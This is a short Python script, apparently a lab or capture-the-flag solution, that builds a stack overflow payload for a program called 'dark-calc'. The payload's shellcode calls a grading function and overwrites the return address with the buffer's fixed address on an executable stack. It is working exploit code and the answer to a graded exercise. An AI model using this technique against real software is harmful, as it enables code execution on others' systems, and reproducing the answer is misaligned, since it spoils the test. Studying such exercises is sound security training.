#!/usr/bin/env python3
"""Task 2: run shellcode on dark-calc's fixed, executable stack."""
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)

BUF = 0x7210800FD0          # &expression
OFF_TO_RET = 0x18

sc  = b"\xbf\x04\x00\x00\x00"   # mov edi, 4
sc += b"\xb8\x87\x1a\x40\x00"   # mov eax, 0x401a87  <grade_eval>
sc += b"\xff\xd0"               # call rax

payload  = sc + b"A" * (OFF_TO_RET - len(sc))
payload += p64(BUF)
payload += b"\n"

sys.stdout.buffer.write(payload)
